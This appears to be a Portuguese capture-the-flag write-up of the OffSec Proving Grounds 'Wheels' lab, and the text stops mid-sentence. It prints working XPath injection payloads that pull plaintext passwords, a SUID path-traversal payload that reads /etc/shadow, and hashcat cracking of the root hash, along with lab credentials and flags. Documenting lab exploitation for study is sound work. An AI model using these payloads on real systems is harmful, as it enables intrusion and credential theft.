---
tags:
  - offsec
  - proving-grounds
  - xpath-injection
  - suid
  - path-traversal
  - hashcat
alvo: 192.168.200.202
servico: "SSH 22/tcp; HTTP 80/tcp"
cve: "N/A"
nivel: intermediário
status: concluído
data: 2026-07-24
---

# Wheels — XPath Injection → SSH → SUID Path Traversal → root

Este documento registra somente comandos executados e saídas realmente obtidas durante a exploração autorizada da máquina **Wheels**, no OffSec Proving Grounds. A investigação ocorreu a partir de `/home/cyberia`, na máquina atacante `192.168.45.221`.

## Índice

- [Como pensar](#como-pensar)
- [Conceitos antes da prática](#conceitos-antes-da-prática)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Rota e conectividade](#fase-1--rota-e-conectividade)
- [Fase 2 — Enumeração de portas e serviços](#fase-2--enumeração-de-portas-e-serviços)
- [Fase 3 — Descoberta da aplicação e do portal](#fase-3--descoberta-da-aplicação-e-do-portal)
- [Fase 4 — Tentativa de XPath no lugar errado](#fase-4--tentativa-de-xpath-no-lugar-errado)
- [Fase 5 — Descoberta do controle frágil por domínio](#fase-5--descoberta-do-controle-frágil-por-domínio)
- [Fase 6 — Confirmação e exploração da XPath Injection](#fase-6--confirmação-e-exploração-da-xpath-injection)
- [Fase 7 — Acesso inicial por SSH](#fase-7--acesso-inicial-por-ssh)
- [Fase 8 — Enumeração SUID e prova local](#fase-8--enumeração-suid-e-prova-local)
- [Fase 9 — Engenharia reversa de get-list](#fase-9--engenharia-reversa-de-get-list)
- [Fase 10 — Leitura de /etc/shadow](#fase-10--leitura-de-etcshadow)
- [Fase 11 — Quebra do hash com hashcat](#fase-11--quebra-do-hash-com-hashcat)
- [Fase 12 — Validação de root e proof](#fase-12--validação-de-root-e-proof)
- [Alternativa didática com Burp Suite](#alternativa-didática-com-burp-suite)
- [Troubleshooting](#troubleshooting)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Checklist — o que sempre observar](#checklist--o-que-sempre-observar)
- [Glossário](#glossário)
- [Auditoria final](#auditoria-final)

## Como pensar

```text
rota VPN
  ↓
22/SSH + 80/HTTP
  ↓
registro normal → login válido → portal negado
  ↓
e-mail público info@wheels.service
  ↓
registro com @wheels.service → portal liberado
  ↓
work=car' → erro SimpleXMLElement::xpath()
  ↓
XPath Injection → usuários + senhas
  ↓
bob:Iamrockinginmyroom1212 → SSH
  ↓
find SUID → /opt/get-list
  ↓
strings/objdump → system("/bin/cat /root/details/%s")
  ↓
../../etc/shadow # employees → hash root
  ↓
hashcat SHA-512 crypt → highschoolmusical
  ↓
SSH root → uid=0 + proof.txt
```

O raciocínio ofensivo foi: observar uma restrição, perguntar qual dado controla essa decisão, criar um teste que produza respostas diferentes e só então avançar.

## Conceitos antes da prática

### XPath Injection

XPath é uma linguagem para selecionar nós de um documento XML, de forma parecida com a maneira como SQL seleciona linhas de um banco relacional. Se uma aplicação concatena entrada do usuário dentro de uma expressão XPath, caracteres como aspas, parênteses, `or`, `|` e seletores como `//password` podem mudar a estrutura da consulta.

Analogia: a aplicação espera que o usuário preencha uma palavra em uma frase pronta. A injeção fecha antecipadamente essa palavra e continua escrevendo uma nova frase com instruções próprias.

Referências usadas durante a investigação:

- https://book.hacktricks.wiki/en/pentesting-web/xpath-injection.html
- https://hekk.one/posts/offsec/pg_practice/wheels/

### SUID

O bit SUID faz um executável rodar com o **UID efetivo do proprietário do arquivo**. Como `/opt/get-list` pertence a root e possui `s` nas permissões, ele pode ler recursos que `bob` não poderia. SUID não é uma vulnerabilidade sozinho; torna-se perigoso quando o programa passa entrada não confiável a operações privilegiadas.

### Path traversal e comentário de shell

Em um caminho, `..` significa “diretório pai”. Partindo de `/root/details/`, `../../etc/shadow` normaliza para `/etc/shadow`. É como voltar dois quarteirões antes de seguir para outro endereço.

O binário ainda usava `system()`. Assim, `/bin/sh` interpretava a linha montada. O caractere `#` começou um comentário: a palavra `employees` permaneceu na entrada para vencer o filtro `strstr`, mas foi ignorada pelo shell.

### Hash SHA-512 crypt

O prefixo `$6$` em `/etc/shadow` identifica SHA-512 crypt, formato Unix que inclui algoritmo, salt e digest. O `hashcat` usa o modo `1800` para testar palavras candidatas contra esse formato.

## Pré-requisitos

| Item | Valor real usado | Finalidade |
|---|---|---|
| Máquina atacante | Linux em `/home/cyberia` | Executar enumeração e cracking |
| IP do atacante | `192.168.45.221` em `tun0` | Origem confirmada pela rota |
| Alvo | `192.168.200.202` | Máquina autorizada |
| `nmap` 7.99 | instalado | Descobrir portas e versões |
| `curl` | instalado | Reproduzir requisições HTTP |
| `whatweb` | instalado | Fingerprint web |
| `feroxbuster` 2.13.1 | instalado | Descoberta de conteúdo |
| `sshpass` + OpenSSH | `/usr/bin/sshpass` | Validar credenciais de modo reproduzível |
| `scp` | OpenSSH | Copiar o ELF para análise local |
| `strings`, `file`, `objdump` | binutils/file | Engenharia reversa estática |
| `hashcat` 7.1.2 | instalado | Quebrar SHA-512 crypt |
| Wordlist | `/usr/share/wordlists/rockyou.txt` | Ataque de dicionário |

> ⚠️ Os comandos com `sshpass -p` expõem senhas na linha de comando e no histórico. Isso só foi aceito neste laboratório descartável para manter a evidência reproduzível.

## Fase 1 — Rota e conectividade

**Em qual máquina?** Atacante, diretório `/home/cyberia`.

**Hipótese:** antes de usar qualquer callback ou explicar o IP local, era necessário descobrir a interface que realmente alcançava o alvo.

**Objetivo:** usar `ip route get` para pedir ao kernel a rota concreta e `ping` para verificar alcance ICMP.

```bash
ip route get 192.168.200.202
ping -c 2 -W 2 192.168.200.202
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `route get` | consulta uma rota específica | revela interface e IP de origem |
| `192.168.200.202` | destino | é o alvo autorizado |
| `-c 2` | envia duas sondagens | prova curta de conectividade |
| `-W 2` | espera até 2 segundos | evita bloqueio longo |

**Saída obtida:**

```text
192.168.200.202 via 192.168.45.254 dev tun0 src 192.168.45.221 uid 0
64 bytes from 192.168.200.202: icmp_seq=1 ttl=61 time=144 ms
64 bytes from 192.168.200.202: icmp_seq=2 ttl=61 time=168 ms
2 packets transmitted, 2 received, 0% packet loss
```

**O que observar:** `dev tun0` demonstra a interface VPN; `src 192.168.45.221` é a origem verificável; as respostas confirmam que o host está ativo.

**Por quê:** isso impede usar um IP de callback escolhido por suposição.

## Fase 2 — Enumeração de portas e serviços

**Em qual máquina?** Atacante.

**Observação:** o host respondia. **Pergunta ofensiva:** quais superfícies TCP estão expostas?

**Objetivo:** usar `nmap` primeiro em todas as portas e depois executar scripts/versionamento somente nas portas encontradas.

```bash
nmap -Pn -p- --min-rate 2000 -T4 -oA /home/cyberia/lab-192.168.200.202/evidence/nmap-all 192.168.200.202
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | não depende de descoberta prévia | o alcance já havia sido validado |
| `-p-` | testa 1–65535/TCP | evita perder porta não padrão |
| `--min-rate 2000` | pede pelo menos 2.000 pacotes/s | acelera o laboratório |
| `-T4` | temporização agressiva controlada | rede de laboratório |
| `-oA caminho` | grava formatos normal, XML e grepable | preserva evidência bruta |

**Saída obtida:**

```text
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
Nmap done: 1 IP address (1 host up) scanned in 39.42 seconds
```

Os valores `22,80` vieram desta saída e foram usados no segundo scan:

```bash
nmap -Pn -sC -sV -p22,80 -oA /home/cyberia/lab-192.168.200.202/evidence/nmap-services 192.168.200.202
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | scripts NSE padrão | coleta metadados seguros |
| `-sV` | detecta versões | identifica OpenSSH e Apache |
| `-p22,80` | limita às portas comprovadas | scan direcionado |
| `-oA` | preserva três formatos | facilita auditoria |

**Saída obtida:**

```text
22/tcp open  ssh  OpenSSH 8.2p1 Ubuntu 4ubuntu0.4
80/tcp open  http Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Wheels - Car Repair Services
```

**Resultado e decisão:** havia uma aplicação web e SSH. Como SSH exige credencial, a enumeração seguiu primeiro pelo HTTP.

## Fase 3 — Descoberta da aplicação e do portal

**Em qual máquina?** Atacante.

**Objetivo:** usar `curl` para obter cabeçalhos e HTML real, e `whatweb` para complementar o fingerprint por assinaturas.

```bash
curl -i --max-time 15 http://192.168.200.202/
whatweb -a 3 http://192.168.200.202/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl -i` | inclui cabeçalhos na saída | mostra servidor, tipo e status |
| `--max-time 15` | limita toda a requisição | evita espera indefinida |
| `whatweb -a 3` | usa agressividade 3 | coleta assinaturas adicionais |

**Saída obtida:**

```text
HTTP/1.1 200 OK
Server: Apache/2.4.41 (Ubuntu)
<a href="register.php" class="nav-item nav-link">Register</a>
<a href="login.php" class="nav-item nav-link">Login</a>
<a href="portal.php" class="nav-item nav-link">Employee Portal</a>
```

```text
Apache[2.4.41], Bootstrap[4,5.0.0], JQuery[3.4.1],
Title[Wheels - Car Repair Services]
```

**Objetivo:** usar `feroxbuster` para confirmar conteúdo conhecido e descobrir recursos não ligados diretamente.

```bash
feroxbuster -u http://192.168.200.202/ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -x php,txt,html -t 30 --timeout 8 -o /home/cyberia/lab-192.168.200.202/evidence/ferox.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-u` | define URL base | aponta ao serviço HTTP |
| `-w` | escolhe wordlist | nomes web comuns |
| `-x` | acrescenta extensões | aplicação demonstrava PHP |
| `-t 30` | 30 workers | velocidade adequada ao lab |
| `--timeout 8` | limita cada requisição | reduz workers presos |
| `-o` | salva resultado | evidência local |

**Saída obtida:**

```text
200 GET http://192.168.200.202/register.php
302 GET http://192.168.200.202/portal.php => login.php
200 GET http://192.168.200.202/config.php
200 GET http://192.168.200.202/assets/header.php
```

> (saída truncada — a real é maior; o scan também enumerou recursos estáticos e foi interrompido após obter os endpoints relevantes)

**O que observar:** `portal.php` existia e redirecionava sem sessão; a página inicial já o revelava, enquanto o brute force confirmou comportamento e arquivos auxiliares.

## Fase 4 — Tentativa de XPath no lugar errado

**Em qual máquina?** Atacante. O `curl` envia o payload; PHP no alvo interpreta os campos.

O formulário real de `login.php` revelou:

```html
<form method="post" action="" name="signin-form">
<input type="text" name="username" pattern="[a-zA-Z0-9]+" required />
<input type="password" name="password" required />
<button type="submit" name="login" value="login">Log In</button>
```

**Hipótese testada:** talvez a XPath Injection estivesse na autenticação.

```bash
curl -sS -i -c /home/cyberia/lab-192.168.200.202/evidence/cookies-xpath1.txt --data-urlencode "username=' or '1'='1" --data-urlencode "password=' or '1'='1" -d 'login=login' http://192.168.200.202/login.php
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | silencia progresso, mantém erros | saída limpa |
| `-i` | mostra cabeçalhos | detecta redirect |
| `-c arquivo` | grava cookies | preserva eventual sessão |
| `--data-urlencode` | codifica o valor do campo | transporta aspas corretamente |
| `-d` | adiciona campo POST | envia o botão `login` |

**Saída obtida:**

```text
HTTP/1.1 200 OK
<p class="error">Username password combination is wrong!</p>
```

**Resultado:** a resposta foi igual ao baseline inválido. Esta tentativa **falhou** e não demonstrou XPath no login.

**Decisão:** explorar o fluxo normal de registro para alcançar o portal, em vez de insistir em um campo sem resposta discriminante.

## Fase 5 — Descoberta do controle frágil por domínio

**Em qual máquina?** Atacante.

O rodapé publicava `info@wheels.service`. Primeiro foi criada uma conta com domínio externo:

```bash
curl -sS -i -c /home/cyberia/lab-192.168.200.202/evidence/session.txt -d 'username=lab202202&email=lab202202%40example.test&password=Lab202202Pass&register=register' http://192.168.200.202/register.php
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-c` | salva PHPSESSID | reutilização no login |
| `-d` | envia corpo form-urlencoded | reproduz o formulário |
| `%40` | representa `@` | codificação do e-mail |

**Saída obtida:**

```text
<p class="success">Your registration was successful!</p>
```

Após autenticar, o acesso ao portal retornou:

```text
HTTP/1.1 200 OK
<h1>Access Denied</h1>
```

**Observação → restrição → pergunta:** a conta era válida, mas não era considerada funcionária. O site publicava o domínio corporativo. Seria o domínio do e-mail usado diretamente como autorização?

Foi então registrada e autenticada uma segunda conta:

```bash
curl -sS -i -c /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt -d 'username=cyberialab&email=cyberialab%40wheels.service&password=CyberiaLab202&register=register' http://192.168.200.202/register.php
curl -sS -i -b /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt -c /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt -d 'username=cyberialab&password=CyberiaLab202&login=login' http://192.168.200.202/login.php
curl -sS -i -b /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt http://192.168.200.202/portal.php
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-b arquivo` | lê cookie salvo | mantém a sessão |
| `-c arquivo` | atualiza cookie | preserva mudanças do login |
| `-d` | envia credenciais por POST | autenticação normal |

**Saída obtida:**

```html
<form action="/portal.php" method="GET">
<select name="work">
<option value="car">Car</option>
<option value="bike">Bike</option>
<button type="submit" name="action" value="search">Search</button>
```

**Resultado e decisão:** a única diferença relevante era `@wheels.service`, e o portal passou a ser exibido. O controle de autorização confiava em um atributo autoatribuído. O novo parâmetro de ataque era `work`.

## Fase 6 — Confirmação e exploração da XPath Injection

### Teste de sintaxe

**Em qual máquina?** Shell atacante → `curl` → GET `work` → PHP/SimpleXML no alvo.

```bash
curl -sS -i -b /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt --get --data-urlencode "work=car'" --data 'action=search' http://192.168.200.202/portal.php
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `--get` | coloca dados na query string | o formulário usa GET |
| `--data-urlencode` | codifica apóstrofo | evita erro de transporte |
| `--data` | adiciona `action=search` | aciona a busca |

**Saída obtida:**

```text
XML Error; No car' entity found
Warning: SimpleXMLElement::xpath(): Invalid expression in /var/www/html/portal.php on line 68
```

**O que observar:** não foi erro SQL. A função e o texto dizem explicitamente que a entrada chegou a `SimpleXMLElement::xpath()`.

### Extração dos usuários

**Hipótese:** fechar o predicado e inserir uma condição sempre verdadeira faria a consulta selecionar todos os usuários.

```bash
curl -sS -i -b /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt --get --data-urlencode "work=') or 1=1 or ('" --data 'action=search' http://192.168.200.202/portal.php
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `')` | fecha string e agrupamento esperados | sai do valor original |
| `or 1=1` | condição verdadeira | seleciona todos os nós |
| `or ('` | equilibra a expressão restante | mantém XPath válido |

**Saída obtida:**

```text
bob
alice
john
dan
alex
selene
```

### Extração das senhas

**Hipótese:** o operador de união XPath `|` poderia juntar ao resultado todos os nós chamados `password`. O byte NUL encerraria o valor antes do sufixo criado pelo PHP.

```bash
curl -sS -i -b /home/cyberia/lab-192.168.200.202/evidence/employee-session.txt 'http://192.168.200.202/portal.php?work=%27%29%5D%7C%2F%2Fpassword%00&action=search'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `%27%29%5D` | decodifica para `')]` | fecha string, parêntese e predicado |
| `%7C` | decodifica para `|` | união de conjuntos XPath |
| `%2F%2Fpassword` | decodifica para `//password` | seleciona nós password em qualquer profundidade |
| `%00` | byte NUL | trunca o sufixo no processamento vulnerável |
| `&` | separa parâmetros GET | envia também `action=search` |

**Saída obtida:**

```text
Iamrockinginmyroom1212
iamarabbitholeand7875
johnloveseverontr8932
lokieismyfav!@#12
alreadydead$%^234
lasagama90809!@
```

**Resultado e decisão:** a ordem dos seis nós de senha correspondia à ordem dos seis usuários retornados. A primeira credencial candidata era `bob:Iamrockinginmyroom1212`, que foi validada diretamente contra SSH.

## Fase 7 — Acesso inicial por SSH

**Em qual máquina?** Atacante; `sshpass` fornece a senha ao cliente SSH, que abre uma sessão no alvo.

> ⚠️ A senha fica visível na lista de processos e no histórico durante a execução.

```bash
sshpass -p 'Iamrockinginmyroom1212' ssh -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10 bob@192.168.200.202 'id; hostname; uname -a; pwd'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sshpass -p` | fornece senha não interativamente | evidência reproduzível |
| `-o StrictHostKeyChecking=accept-new` | aceita chave nova, rejeita mudança | primeiro contato controlado |
| `-o ConnectTimeout=10` | limita conexão | falha rápida |
| `bob@IP` | usuário e alvo | credencial extraída |
| string final | comandos remotos | prova de identidade e sistema |
| `;` | executa os comandos em sequência | coleta compacta |

**Saída obtida:**

```text
uid=1000(bob) gid=1000(bob) groups=1000(bob)
wheels
Linux wheels 5.4.0-122-generic #138-Ubuntu SMP Wed Jun 22 15:00:31 UTC 2022 x86_64
/home/bob
```

**Resultado:** acesso inicial confirmado como usuário sem privilégios.

## Fase 8 — Enumeração SUID e prova local

**Em qual máquina?** O comando completo parte do atacante via SSH; `find`, `ls` e `cat` executam no alvo.

**Objetivo:** usar `find` para localizar executáveis com SUID e identificar binários fora do conjunto padrão.

> ⚠️ `sshpass -p` expõe a senha de laboratório na linha de comando.

```bash
sshpass -p 'Iamrockinginmyroom1212' ssh bob@192.168.200.202 'find / -perm -4000 -type f -ls 2>/dev/null'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `find /` | percorre todo o filesystem | enumeração abrangente |
| `-perm -4000` | exige bit SUID | encontra execução com UID do dono |
| `-type f` | limita a arquivos | ignora outros objetos |
| `-ls` | mostra metadados | evidencia dono e permissões |
| `2>/dev/null` | descarta stderr | suprime “Permission denied” |
| `>` | redireciona | aqui `2>` trata apenas descritor 2 |

**Saída relevante obtida:**

```text
180178 20 -rwsr-sr-x 1 root root 16808 May 11 2022 /opt/get-list
```

> (saída truncada — a real é maior e contém SUIDs padrão do Ubuntu e de snaps)

**O que observar:** `/opt/get-list` é customizado, pequeno, pertence a root e tem SUID/SGID. Isso o tornou o melhor alvo de análise.

Antes de ler a flag local, o nome foi revelado por `ls -la /home/bob`:

```text
-rw-r--r-- 1 bob bob 33 Jul 24 16:50 local.txt
```

**Payload executado no alvo — não executar isoladamente no atacante:**

> ⚠️ `sshpass -p` expõe a senha de laboratório na linha de comando.

```bash
sshpass -p 'Iamrockinginmyroom1212' ssh bob@192.168.200.202 'cat /home/bob/local.txt'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /home/bob/local.txt` | lê a prova descoberta | confirma objetivo de usuário |

**Saída obtida:**

```text
940649f695a792f25159b75302b731af
```

## Fase 9 — Engenharia reversa de get-list

### Comportamento

**Payload executado no alvo — não executar isoladamente no atacante:**

> ⚠️ `sshpass -p` expõe a senha de laboratório na linha de comando.

```bash
sshpass -p 'Iamrockinginmyroom1212' ssh bob@192.168.200.202 'printf "employees\n" | /opt/get-list; printf "invalid\n" | /opt/get-list'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `printf` | produz entrada exata | automatiza stdin |
| `\n` | newline | equivale a Enter |
| `|` | envia stdout à entrada do binário | responde ao prompt |
| `;` | executa o segundo teste depois | compara válido e inválido |

**Saída obtida:**

```text
bob
alice
john
dan
alex
selene
Which List do you want to open? [customers/employees]: Opening File....
Which List do you want to open? [customers/employees]: Oops something went wrong!!
```

### Cópia e integridade do artefato

**Objetivo:** usar `scp` para copiar o ELF do alvo para análise estática sem modificar o original.

> ⚠️ `sshpass -p` expõe a senha de laboratório na linha de comando.

```bash
sshpass -p 'Iamrockinginmyroom1212' scp bob@192.168.200.202:/opt/get-list /home/cyberia/lab-192.168.200.202/evidence/get-list
ls -l /home/cyberia/lab-192.168.200.202/evidence/get-list
sha256sum /home/cyberia/lab-192.168.200.202/evidence/get-list
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `scp origem destino` | transfere por SSH | cópia autenticada |
| `ls -l` | verifica existência/tamanho | ciclo de vida do artefato |
| `sha256sum` | calcula digest | identifica exatamente a cópia |

**Saída obtida:**

```text
-rwxr-xr-x 1 root root 16808 Jul 24 13:55 /home/cyberia/lab-192.168.200.202/evidence/get-list
22399045ebc78a68702d1811731fbf1779865ddb1245b8cbca2a45950d2e2775  /home/cyberia/lab-192.168.200.202/evidence/get-list
```

### Análise estática

**Objetivo:** usar `file`, `strings` e `objdump` para identificar formato, strings sensíveis e fluxo de `main`.

```bash
file /home/cyberia/lab-192.168.200.202/evidence/get-list
strings -a /home/cyberia/lab-192.168.200.202/evidence/get-list
objdump -d -M intel /home/cyberia/lab-192.168.200.202/evidence/get-list
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `file` | identifica formato | confirma ELF x86-64 não stripped |
| `strings -a` | procura texto em todo o arquivo | revela comandos e filtros |
| `objdump -d` | desmonta seções executáveis | valida o fluxo real |
| `-M intel` | sintaxe Intel | facilita leitura dos operandos |

**Saída obtida:**

```text
ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped
strstr
system
geteuid
setuid
customers
employees
/bin/cat /root/details/%s
```

Trechos confirmados em `main`:

```text
call strstr@plt
call snprintf@plt
call geteuid@plt
call setuid@plt
call system@plt
```

**Interpretação:** o programa rejeita `;`, `|` e `&`, mas apenas procura as substrings `customers` ou `employees`. Em seguida monta `/bin/cat /root/details/%s`, troca o UID real para o EUID root e entrega a string a `system()`. Não há canonicalização do caminho nem separação segura de argumentos.

## Fase 10 — Leitura de /etc/shadow

### Prova discriminante com /etc/passwd

**Em qual máquina?** Atacante transporta por SSH; `printf`, pipe e `/opt/get-list` executam no alvo; `system()` chama `/bin/sh`.

**Payload executado no alvo — não executar isoladamente no atacante:**

> ⚠️ `sshpass -p` expõe a senha de laboratório na linha de comando.

```bash
sshpass -p 'Iamrockinginmyroom1212' ssh bob@192.168.200.202 'printf "../../etc/passwd # employees\n" | /opt/get-list'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `../../etc/passwd` | sobe de `/root/details` para `/` e entra em `/etc` | teste legível e não secreto |
| espaço + `#` | inicia comentário no `/bin/sh` | impede `employees` de virar argumento |
| `employees` | satisfaz `strstr` | vence o filtro frágil |
| `|` | alimenta stdin | envia payload ao prompt |

**Saída obtida:**

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bob:x:1000:1000::/home/bob:/bin/sh
mysql:x:113:117:MySQL Server,,,:/nonexistent:/bin/false
```

> (saída truncada — a real é maior e contém todas as contas de `/etc/passwd`)

**Resultado e decisão:** o traversal foi confirmado e o comentário funcionou. O mesmo mecanismo SUID poderia ler `/etc/shadow`.

### Leitura privilegiada

**Payload executado no alvo — não executar isoladamente no atacante:**

> ⚠️ `sshpass -p` expõe a senha de laboratório na linha de comando.

```bash
sshpass -p 'Iamrockinginmyroom1212' ssh bob@192.168.200.202 'printf "../../etc/shadow # employees\n" | /opt/get-list'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `/etc/shadow` | arquivo de hashes | objetivo de escalada |
| restante do payload | igual ao teste anterior | mantém o teste com uma única variável alterada |

**Saída relevante obtida:**

```text
root:$6$Hk74of.if9klVVcS$EwLAljc7.DOnqZqVOTC0dTa0bRd2ZzyapjBnEN8tgDGrR9ceWViHVtu6gSR.L/WTG398zZCqQiX7DP/1db3MF0:19123:0:99999:7:::
bob:$6$9hcN2TDv4v9edSth$KYm56Aj6E3OsJDiVUOU8pd6hOek0VqAtr25W1TT6xtmGTPkrEni24SvBJePilR6y23v6PSLya356Aro.pHZxs.:19123:0:99999:7:::
```

> (saída truncada — a real é maior e contém todas as entradas de `/etc/shadow`)

## Fase 11 — Quebra do hash com hashcat

O hash de root extraído foi salvo localmente em:

`/home/cyberia/lab-192.168.200.202/evidence/root.hash`

Seu conteúdo integral:

```text
$6$Hk74of.if9klVVcS$EwLAljc7.DOnqZqVOTC0dTa0bRd2ZzyapjBnEN8tgDGrR9ceWViHVtu6gSR.L/WTG398zZCqQiX7DP/1db3MF0
```

A criação foi feita durante a exploração com edição controlada; a verificação real foi:

```bash
ls -l /usr/share/wordlists/rockyou.txt /home/cyberia/lab-192.168.200.202/evidence/root.hash
sha256sum /home/cyberia/lab-192.168.200.202/evidence/root.hash
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | verifica arquivos e tamanhos | comprova hash e wordlist |
| `sha256sum` | digest do artefato | integridade |

**Saída obtida:**

```text
-rw-r--r-- 1 root root 107 Jul 24 13:55 /home/cyberia/lab-192.168.200.202/evidence/root.hash
-rw-r--r-- 1 root root 139921507 May 7 07:16 /usr/share/wordlists/rockyou.txt
2e968d9093ea7e4ce7de9167f5c0c272b0e8b49a1227f3d1ea3db714887cb4bd  /home/cyberia/lab-192.168.200.202/evidence/root.hash
```

**Objetivo:** usar `hashcat` no modo correspondente ao prefixo `$6$`.

```bash
hashcat -m 1800 -a 0 /home/cyberia/lab-192.168.200.202/evidence/root.hash /usr/share/wordlists/rockyou.txt --potfile-path /home/cyberia/lab-192.168.200.202/evidence/hashcat.pot --status --status-timer=5
hashcat -m 1800 /home/cyberia/lab-192.168.200.202/evidence/root.hash --show --potfile-path /home/cyberia/lab-192.168.200.202/evidence/hashcat.pot
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-m 1800` | SHA-512 crypt Unix | corresponde a `$6$` |
| `-a 0` | ataque de dicionário | usa rockyou sem regras |
| `--potfile-path` | potfile isolado | evidência específica do lab |
| `--status` | mostra progresso | registra desempenho |
| `--status-timer=5` | status a cada 5 s | execução curta |
| `--show` | exibe hash quebrado | confirmação final |

**Saída obtida:**

```text
Status...........: Cracked
Hash.Mode........: 1800 (sha512crypt $6$, SHA512 (Unix))
Recovered........: 1/1 (100.00%) Digests
Progress.........: 6720/14344385 (0.05%)
$6$Hk74of.if9klVVcS$EwLAljc7.DOnqZqVOTC0dTa0bRd2ZzyapjBnEN8tgDGrR9ceWViHVtu6gSR.L/WTG398zZCqQiX7DP/1db3MF0:highschoolmusical
```

**Resultado:** senha de root recuperada como `highschoolmusical`.

## Fase 12 — Validação de root e proof

> ⚠️ A senha de root foi fornecida em texto puro a `sshpass` apenas neste laboratório autorizado.

```bash
sshpass -p 'highschoolmusical' ssh -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10 root@192.168.200.202 'id; whoami; hostname; pwd; ls -la /root'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `root@192.168.200.202` | autentica diretamente como root | valida a credencial |
| `id` e `whoami` | mostram UID e nome | prova inequívoca |
| `ls -la /root` | descobre arquivos | precede a leitura da proof |

**Saída obtida:**

```text
uid=0(root) gid=0(root) groups=0(root)
root
wheels
/root
-rw------- 1 root root 33 Jul 24 16:50 proof.txt
```

O nome `proof.txt` foi descoberto acima.

**Payload executado no alvo — não executar isoladamente no atacante:**

> ⚠️ `sshpass -p` expõe a senha de root na linha de comando.

```bash
sshpass -p 'highschoolmusical' ssh root@192.168.200.202 'cat /root/proof.txt'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /root/proof.txt` | lê a prova descoberta | confirma domínio total |

**Saída obtida:**

```text
cf4a3ed2cdc90f587b327c85c84f8539
```

## Alternativa didática com Burp Suite

**Não executado nesta máquina — alternativa didática**

Para estudar visualmente a XPath Injection, o usuário pode fazer tudo pela
interface gráfica do Burp, sem montar a primeira requisição manualmente:

1. Abra **Proxy → Proxy settings** e confirme que existe um listener ativo em
   `127.0.0.1:8080`.
2. Clique em **Proxy → Open browser**. Esse navegador já nasce configurado para
   passar pelo Burp; para este alvo HTTP não é necessário instalar certificado.
3. Em **Proxy → Intercept**, deixe **Intercept is off** durante o cadastro e o
   login, para a navegação não parar em cada imagem, CSS ou JavaScript.
4. No navegador do Burp, abra `http://192.168.200.202/register.php`, registre uma
   conta com e-mail terminado em `@wheels.service`, faça login e abra
   `portal.php`.
5. Selecione `Car` e clique em **Search**. A requisição ficará registrada mesmo
   com a interceptação desligada.
6. Volte a **Proxy → HTTP history**. Use a caixa de filtro para mostrar apenas o
   host `192.168.200.202` e procure a linha cujo método é `GET`, cujo caminho é
   `/portal.php` e cuja query contém `work=car`.
7. Selecione essa linha. No painel inferior, abra **Request → Raw** para enxergar
   a requisição completa e **Response → Raw** ou **Render** para comparar o HTML
   bruto com a página visual.

O pedido que o usuário deve identificar graficamente no histórico é:

```http
GET /portal.php?work=car&action=search HTTP/1.1
Host: 192.168.200.202
Cookie: PHPSESSID=VALOR_DA_SUA_SESSAO
```

Clique com o botão direito nessa linha e escolha **Send to Repeater** — ou use
`Ctrl+R`. Abra a aba **Repeater**, confirme que o cookie `PHPSESSID` está
presente e clique em **Send** uma vez sem alterações. Essa resposta é o
**baseline**: ela deve listar apenas os usuários associados a `car`.

Depois, altere somente o valor de `work` e clique em **Send** após cada teste:

```text
car
car'
') or 1=1 or ('
')] | //password<NUL>
```

### O que identificar visualmente em cada resposta

| Valor colocado em `work` | Onde olhar no Burp | Pista visual esperada | Interpretação |
|---|---|---|---|
| `car` | **Response → Render** ou busca por `<td>` em **Raw** | lista normal e ausência de warnings | baseline funcional |
| `car'` | **Response → Raw**; procure `SimpleXMLElement` | `Invalid expression` e caminho `/var/www/html/portal.php` | prova de que a entrada alcançou um interpretador XPath |
| `') or 1=1 or ('` | **Response → Render** | seis nomes: `bob`, `alice`, `john`, `dan`, `alex`, `selene` | condição booleana alterou o conjunto selecionado |
| payload de união | **Response → Render** ou busca por `Iamrocking` em **Raw** | valores de senha aparecem nas células da tabela | seleção arbitrária dos nós `password` |

No painel lateral **Inspector**, expanda **Request query parameters** e selecione
`work`. O Inspector permite editar o valor já decodificado; ao voltar para
**Request → Raw**, o Burp mostra como ele foi codificado na URL. Compare sempre
